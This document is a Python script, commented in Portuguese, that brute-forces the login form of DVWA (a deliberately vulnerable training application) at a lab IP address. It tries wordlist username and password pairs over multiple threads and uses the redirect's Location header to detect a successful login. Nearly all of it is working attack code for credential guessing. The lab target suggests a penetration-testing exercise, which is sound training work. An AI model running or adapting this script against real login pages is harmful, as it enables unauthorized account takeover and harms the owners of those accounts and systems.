#!/usr/bin/env python3
"""
Brute force controlado no login.php do DVWA (Security: High).

Motivo de existir: o Medusa NAO resolve este formulario.
  - -M http  -> so Basic/Digest auth, nao tem opcao FORM (ver src/modsrc/http.c)
  - -M web-form -> so aceita 200 OK; aqui TUDO responde 302
E o DVWA desta instancia responde 302 nos dois casos:
  falha   -> Location: login.php   (corpo vazio, Content-Length: 0)
  sucesso -> Location: index.php   (+ Set-Cookie security=high)
Unico discriminador confiavel: o header Location.

Uso:
  python3 dvwa_brute.py -t http://192.168.56.101/dvwa/login.php -u admin -P pass.txt
  python3 dvwa_brute.py -t ... -U users.txt -P /usr/share/wordlists/rockyou.txt -T 4
"""
import argparse
import sys
import time
import urllib.error
import urllib.parse
import urllib.request
from concurrent.futures import ThreadPoolExecutor


class NoRedirect(urllib.request.HTTPRedirectHandler):
    def redirect_request(self, req, fp, code, msg, headers, newurl):
        return None  # nao segue o 302: queremos ler o Location


opener = urllib.request.build_opener(NoRedirect)


def attempt(target, user, password, timeout=15.0):
    data = urllib.parse.urlencode(
        {"username": user, "password": password, "Login": "Login"}
    ).encode()
    req = urllib.request.Request(target, data=data, method="POST")
    t0 = time.time()
    try:
        resp = opener.open(req, timeout=timeout)
        code, location = resp.getcode(), resp.headers.get("Location", "")
        resp.read()
    except urllib.error.HTTPError as e:  # 3xx/4xx/5xx caem aqui
        code, location = e.code, e.headers.get("Location", "")
        try:
            e.read()
        except Exception:
            pass
    elapsed = time.time() - t0

    hit = code in (301, 302, 303, 307) and "index.php" in location
    return hit, code, location, elapsed


def main():
    ap = argparse.ArgumentParser()
    ap.add_argument("-t", "--target", required=True, help="URL completa do login.php")
    ap.add_argument("-u", "--user", help="usuario unico")
    ap.add_argument("-U", "--users", help="arquivo de usuarios")
    ap.add_argument("-P", "--passwords", required=True, help="arquivo de senhas")
    ap.add_argument("-T", "--threads", type=int, default=1, help="threads (default 1)")
    ap.add_argument("-f", "--first", action="store_true", help="parar no primeiro acerto")
    args = ap.parse_args()

    if not args.user and not args.users:
        ap.error("informe -u ou -U")

    users = [args.user] if args.user else [
        l.strip() for l in open(args.users, encoding="utf-8", errors="ignore") if l.strip()
    ]
    passes = [l.strip() for l in open(args.passwords, encoding="utf-8", errors="ignore") if l.strip()]

    print(f"[*] alvo    : {args.target}")
    print(f"[*] usuarios: {len(users)}  senhas: {len(passes)}  threads: {args.threads}")
    print("[*] regra   : 302 + Location=index.php => SUCESSO\n")

    jobs = [(u, p) for u in users for p in passes]
    found = []

    def work(job):
        u, p = job
        hit, code, loc, el = attempt(args.target, u, p)
        status = "SUCCESS" if hit else "fail"
        print(f"{status:<8} {u:<10} {p:<20} {code} {el:5.2f}s  {loc}")
        return (u, p) if hit else None

    if args.threads <= 1:
        for job in jobs:
            r = work(job)
            if r:
                found.append(r)
                if args.first:
                    break
    else:
        with ThreadPoolExecutor(max_workers=args.threads) as ex:
            for r in ex.map(work, jobs):
                if r:
                    found.append(r)
                    if args.first:
                        break

    print("\n=== resultado ===")
    if found:
        for u, p in found:
            print(f"ACCOUNT FOUND: host={args.target} user={u} password={p}")
        return 0
    print("nenhuma credencial encontrada nesta lista")
    return 1


if __name__ == "__main__":
    sys.exit(main())
